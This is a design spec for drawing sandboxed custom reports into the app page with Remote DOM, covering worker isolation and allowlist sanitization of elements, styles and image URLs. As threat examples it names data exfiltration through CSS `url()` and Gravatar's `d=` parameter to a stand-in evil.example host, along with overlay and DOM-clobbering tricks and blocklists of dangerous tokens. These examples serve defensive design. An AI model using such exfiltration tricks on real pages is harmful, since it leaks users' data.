# spec/045 — Idea: render custom reports in the app page with Remote DOM

> What worker reports can do **now** is in [docs/custom-reports-worker.md](../../docs/custom-reports-worker.md);
> this page is the original design.

Status: **spiked, go recommended** (7 Dec 2026). The spike (branch `045-remote-dom-spike`, code in
`spikes/remote-dom/`) ran report code in a worker started by `/report-frame` and drew it in the host page as real
Atlaskit; results and what's still unproven are in [remote-dom-worker/spike.md § Findings](./remote-dom-worker/spike.md#findings-7-dec-2026-chrome-1580812710).
It changes the trust model (see [What changes in the trust model](#what-changes-in-the-trust-model)); production
work is gated on the sanitizer attack suite listed there under "Next".

## Summary

Today a custom report's `report.html` runs **and draws** inside a sandboxed `srcdoc` frame. The idea:
keep running the report's code in the sandbox, but have it **draw into the app page** through
[Shopify's Remote DOM](https://github.com/Shopify/remote-dom). The report writes ordinary React; the
host mirrors its element tree into the real page, rendering only allowlisted elements, attributes and
styles, and maps higher-level elements to real Atlaskit components.

What we'd gain:

- Reports use **real Atlaskit** (theme, focus, popups, accessibility) instead of copies.
- Popups, tooltips and modals position against the real page; no frame sizing or style shipping.
- Agents write normal React against a typed component kit, which they do well.

What we'd give up:

- The frame is a **deny-everything** boundary that fails safe. Host-side rendering is an **allowlist**;
  any gap in the sanitizer is a hole.
- Libraries that touch `document`/`window` (most charting libraries, rich text editors, `@atlaskit/*`
  imported directly) can't run in the report. Data/math libraries (lodash, date-fns, `d3-scale`,
  `d3-shape`) are fine.
- No synchronous layout reads (`getBoundingClientRect`, real DOM refs).

## How it works

```
App page (host)                                  Sandbox (remote)
─────────────────────────────                    ──────────────────────────────────
<RemoteRootRenderer>                             React + react-dom on a polyfilled DOM
  sanitizes attributes/styles                    <ui-button>, <div>, <svg>… (remote elements)
  maps ui-* → Atlaskit components   ◄── mutations (postMessage) ───
  renders allowlisted HTML/SVG       ─── events (click, change) ──►
```

- **Remote** (where report code runs): `@remote-dom/core/polyfill` + `@remote-dom/react/polyfill` give
  react-dom a fake DOM. The report renders into a `remote-root` element connected to the host.
- **Host** (app page): `RemoteReceiver` holds the mirrored tree; `RemoteRootRenderer` renders it with a
  map of element name → host React component. Event callbacks cross the bridge as async calls.

### Where the remote runs

Keep it in the **existing sandbox**: app → `/report-frame` (`Connection-Allowlist: ()` + report CSP) →
`srcdoc` + `sandbox="allow-scripts"` frame. The frame becomes invisible; only the bridge connection
changes.

**Run the report's code in a worker started inside that frame, not in the frame's window.** This is
what closes the window-handle leak (see [cdn-response-headers.md](./cdn-response-headers.md)): a page
holding a handle to the app's tab can reach any **window** in it through `frames[]` and hand it a
`MessagePort`. A worker isn't a window, so it can't be reached that way. The frame's window then runs
only our bootstrap, which:

- starts the report as a `blob:` worker and relays between the host (`parent`) and the worker;
- ignores messages that aren't from `parent`, and never passes a port or a foreign message to the
  worker.

Checked in Chrome 158 (`spikes/connection-allowlist/worker.mjs`, 6 Dec). The worker starts in the
opaque-origin frame once the report CSP allows `worker-src blob:`, and it has no network:

- `fetch` is blocked;
- a `WebSocket` is created but nothing reaches the server;
- `RTCPeerConnection` doesn't exist in workers.

An attacker that opened the app and posted a `MessagePort` to `frames[0].frames[0]` reached only the
bootstrap and got nothing back.

**Other browsers (13 Dec 2026).** These checks ran in Chrome, where `Connection-Allowlist` also applies. The worker
renderer doesn't need that header: the worker inherits the frame page's CSP (`default-src 'none'`), which blocks its
network in any browser, and workers have no WebRTC. Running in every modern browser, not only Chrome 158+, is a goal of
this renderer; it still needs checking in Firefox and Safari (`docs/custom-reports-worker.md` § Where it runs).

Remote DOM is built for this: its polyfill gives react-dom a fake DOM
in a worker. With all report code in the worker, this leak is closed without
`Cross-Origin-Opener-Policy`. The frame renderer (`report.html` runs as a page) can't do this, so
while it exists it still needs COOP.

**A worker on its own is not a sandbox.** A worker started by the app page runs on the app's origin
(`fetch` with credentials, IndexedDB). Never run report code in a worker created by the app page; only
in one created inside the sandboxed frame.

## Authoring

Report code is ordinary React: components, hooks, state, effects. The one rule: render only with
the kit's components and allowlisted HTML/SVG elements.

```tsx
import { useMemo, useState } from 'react';
import { Button, Lozenge, Chart } from '@report-ui';
import { useIssues } from '@report-sdk';

function StatusBadge({ status }: { status: string }) {
  return <Lozenge appearance={status === 'blocked' ? 'removed' : 'success'}>{status}</Lozenge>;
}

export default function Report() {
  const issues = useIssues();
  const [onlyBlocked, setOnlyBlocked] = useState(false);
  const shown = useMemo(() => issues.filter((i) => !onlyBlocked || i.status === 'blocked'), [issues, onlyBlocked]);

  return (
    <div style={{ display: 'flex', flexDirection: 'column', gap: 8 }}>
      <Button appearance="primary" onClick={() => setOnlyBlocked((b) => !b)}>
        {onlyBlocked ? 'Show all' : 'Only blocked'}
      </Button>
      {shown.map((i) => (
        <StatusBadge key={i.key} status={i.status} />
      ))}
      <Chart
        spec={{ mark: 'bar', data: { values: shown }, encoding: { x: { field: 'team' }, y: { aggregate: 'count' } } }}
      />
    </div>
  );
}
```

The kit (`@report-ui`) and the remote bootstrap are ours, written once:

```ts
// elements.ts — shared by remote and host
import { RemoteElement } from '@remote-dom/core/elements';

export class ButtonElement extends RemoteElement {
  static remoteAttributes = ['appearance'];
  static remoteEvents = ['click'];
}
customElements.define('ui-button', ButtonElement);

// index.ts — remote React wrappers
import { createRemoteComponent } from '@remote-dom/react';
export const Button = createRemoteComponent('ui-button', ButtonElement, {
  eventProps: { onClick: { event: 'click' } },
});
```

```tsx
// host
import { RemoteReceiver, RemoteRootRenderer, createRemoteComponentRenderer } from '@remote-dom/react/host';
import AkButton from '@atlaskit/button/new';

const components = new Map([['ui-button', createRemoteComponentRenderer(AkButton)] /* … */]);
const receiver = new RemoteReceiver(); // its `connection` goes to the sandbox over the bridge
<RemoteRootRenderer receiver={receiver} components={components} />;
```

TypeScript types on the kit catch any component that isn't in it. The host sends a console warning to the
report whenever it drops an element, attribute, style or URL, so agents can see what to fix.

## Atlaskit

Each exposed component gets a thin adapter (remote element + host mapping, ~10–30 lines), not a rewrite.

| Atlaskit pattern                                                                 | Works? | Handling                                                                   |
| -------------------------------------------------------------------------------- | ------ | -------------------------------------------------------------------------- |
| Plain data props (`appearance`, `isDisabled`, `rows` as JSON)                    | Yes    | Passed through                                                             |
| Callbacks (`onClick`, `onChange`)                                                | Yes    | Become async calls over the bridge                                         |
| `ReactNode` props (`DynamicTable` cell `content`, modal header, tooltip content) | Yes    | Remote DOM slots: a child with `slot="header"` becomes the prop            |
| Popups, tooltips, dropdowns, focus traps                                         | Yes    | Real host DOM, so better than in a frame                                   |
| Synchronous callbacks that return values (`filterOption`, `formatOptionLabel`)   | No     | Can't cross an async bridge; offer declarative props or host defaults      |
| Fast controlled inputs (`value` + `onChange` per keystroke)                      | Partly | Round-trip lag can move the cursor; keep state on the host or uncontrolled |
| `ref` / imperative APIs                                                          | Partly | Expose specific methods only                                               |

## HTML elements and attributes

Most structural, text, table, list, form-control and SVG drawing elements are allowed, with every
attribute checked against an allowlist. Blocked or restricted:

| Block / restrict                                                            | Why                                                                                         |
| --------------------------------------------------------------------------- | ------------------------------------------------------------------------------------------- |
| `<script>`, `<iframe>`, `<object>`, `<embed>`, `<base>`, `<meta>`, `<link>` | Run code, load content or change how the page resolves URLs                                 |
| `<style>`                                                                   | Would restyle the whole app, not just the report                                            |
| `popover` attribute, modal `<dialog>`                                       | Render in the browser's top layer, which escapes the container's `contain: paint`           |
| `<img src>`, `srcset`, `<video>`/`<audio>` `src`                            | Network requests; see [Images](#images)                                                     |
| `<a href>`                                                                  | `https:` only, `rel="noopener noreferrer"`, open through `shared/open-external.ts`          |
| `<form action>`, `formaction`                                               | Submitting to other sites; drop them (forms still work in React)                            |
| `<input type="password">`, `autocomplete`                                   | The page is the app's origin, so a password manager may autofill saved credentials          |
| `id`, `name`                                                                | Can overwrite page globals (DOM clobbering) and clash with app ids; prefix per report       |
| SVG `<use href>`, `xlink:href`, `<foreignObject>`                           | External loads; an HTML escape hatch inside SVG                                             |
| `on*` attributes, `innerHTML`, `dangerouslySetInnerHTML`                    | Remote DOM already routes events through the bridge and drops HTML injection; keep enforced |

## Styles

Raw `style` and `className` are allowed. The frame gives us two things for free that the host has to
do itself:

1. **Stay inside the report's box.** `position: fixed; inset: 0; z-index: 99999` would cover the app
   (fake login dialogs, invisible overlays on real buttons). Fix: the report container gets
   `contain: paint; overflow: clip; isolation: isolate`. `contain: paint` makes it the containing
   block for fixed descendants and clips everything to it. (Top-layer elements escape it, hence the
   `popover`/`<dialog>` rule above.)
2. **No network requests.** The app page has no report CSP (handoff §3.6), so
   `background-image: url(https://evil.example/?d=…)` would send data out. Same for `border-image`,
   `list-style-image`, `cursor`, `mask`, `filter: url()`, `content: url()`. Fix: the host parses `style`
   into an object, allowlists properties, and rejects any value containing `url(`, `image-set(`,
   `image(`, `src(`, `expression(` or `-moz-binding`, except as described under [Images](#images).

`className` only reaches CSS we ship (Tailwind, app classes), so it's low risk.

## Images

Example: a report shows assignee avatars as background images.

```tsx
<div
  style={{
    width: 24,
    height: 24,
    borderRadius: '50%',
    backgroundSize: 'cover',
    backgroundImage: `url(${issue.fields.Assignee.avatarUrls['48x48']})`,
  }}
/>
```

Rule: **a report may only use image URLs the host put into its data, matched exactly.**

1. When sending issues, the host collects the known image fields (`Issue Type.iconUrl`,
   `Priority.iconUrl`, `Assignee`/`Reporter.avatarUrls.*`, project avatars) into a `Set<string>`.
2. `url()` is allowed only in `backgroundImage` (not the `background` shorthand), and in `img src`.
   Every URL must be in the set; gradients pass since they make no request.

   ```ts
   function checkBackgroundImage(value: string, allowed: Set<string>): string[] | null {
     const urls = [...value.matchAll(/url\(\s*(['"]?)([^'")]*)\1\s*\)/g)].map((m) => m[2]);
     const rest = value.replace(/url\([^)]*\)/g, '');
     if (/\b(url|image-set|image|src|expression)\s*\(/i.test(rest)) return null;
     return urls.every((u) => allowed.has(u)) ? urls : null;
   }
   ```

3. Allowed URLs go through `resolveJiraImageSrc` (`src/shared/jira-image-src.ts`), the same path as
   `JiraImage`, so Forge's API-gateway icons load via the host fetch (spec/040). Nothing renders until
   the image source is resolved.

**Why exact matching, not a domain allowlist.** Jira user avatars look like
`https://secure.gravatar.com/avatar/<hash>?d=https%3A%2F%2Favatar-management--avatars…atl-paas.net%2F…`.
Gravatar fetches the `d=` URL server-side, so allowing `secure.gravatar.com` would let a report send
data out through `?d=https://evil.example/?data=…`. Any image host with redirects or fetch-through
parameters has the same problem. With exact matching, a report can only pick _which_ provided image to
show.

Later: `<JiraAvatar user={…} />` / `<IssueTypeIcon issue={…} />` (Atlaskit `Avatar`) so most reports
never write `url()`; and `useImage(url)` for images that aren't in the data (the host fetches under its
own policy and returns a `blob:` URL that it adds to the set).

## Charts

Charting libraries that use the DOM can't run in the report. Options, which can be combined:

1. **Spec-driven chart element on the host (default).** `<Chart spec={…}>` backed by Vega-Lite or
   ECharts; the report passes JSON only. Agents write these specs well. (Atlaskit has no charts.) The
   spec needs the same URL rules: no `data.url`, no image marks with external URLs, no `href` encodings.
2. **SVG primitives** (`svg`, `g`, `path`, `rect`, `circle`, `line`, `text`, …) with the attribute rules
   above. `d3-scale`/`d3-shape`/visx math works in the report; good for bespoke visuals like Gantt
   bars. No text measurement.
3. **OffscreenCanvas** transferred into the sandbox (Chart.js and ECharts support it). Fast; tooltips
   and hover need pointer events forwarded by hand.

## What changes in the trust model

- Today the rule is "never mount a report outside `/report-frame`" (next-steps §6). With this idea the
  report's **code** still runs only there, but its **output** renders in the app page. The sanitizer
  becomes a security control, next to the sandbox.
- The report CSP and `Connection-Allowlist` no longer cover what the report draws; the
  [Styles](#styles), [Images](#images) and element rules have to replace them for that output.
- WebRTC: unchanged for code (it stays in the sandbox). Workers have no `RTCPeerConnection`, and the
  worker inside the frame stays under `Connection-Allowlist` (checked, see
  [Where the remote runs](#where-the-remote-runs)).
- Window handles: with the report's code in a worker inside the frame, a page holding a handle to the
  app's tab can't reach it, so this renderer doesn't need COOP to close that leak. The report CSP
  gains `worker-src blob:`.

## Open questions

1. Replace the frame renderer, or offer both (`"render": "frame" | "host"` in the file declaration)?
   Keeping the frame as an escape hatch covers canvas, D3 selections and arbitrary libraries. But while the frame
   renderer exists, the app still needs COOP to close the window-handle leak.
2. Which Atlaskit components go in the first kit (Button, Lozenge, Avatar, Tooltip, DynamicTable,
   Select, Tabs, Modal, primitives `Box`/`Stack`/`Inline`, …)?
3. Vega-Lite or ECharts for `<Chart>`?
4. Does this fit the two-way bridge (next-steps §5.3) as one more message channel, or replace it?
5. Forge: does the Custom UI CSP allow the host renderer's needs (it already renders Atlaskit)?

## Proving it (if pursued)

1. **Spike:** Remote DOM inside the existing `srcdoc` frame, host renderer in the app, three adapters
   (Button, Lozenge, `div` with sanitized `style`). Check: a click in the host reaches report state and
   re-renders.
2. **Sanitizer tests:** one attack per row of the element table, plus `url()` variants, `position:
fixed` escape and top-layer escape, added to `playwright/sandbox/reports/attack.html`; `npm run
test:sandbox` must stay green and the control runs must see escapes.
3. **Agent check:** an agent builds a real report from the kit's catalog doc against bitovi-training
   (building-custom-reports skill) without hand-holding.
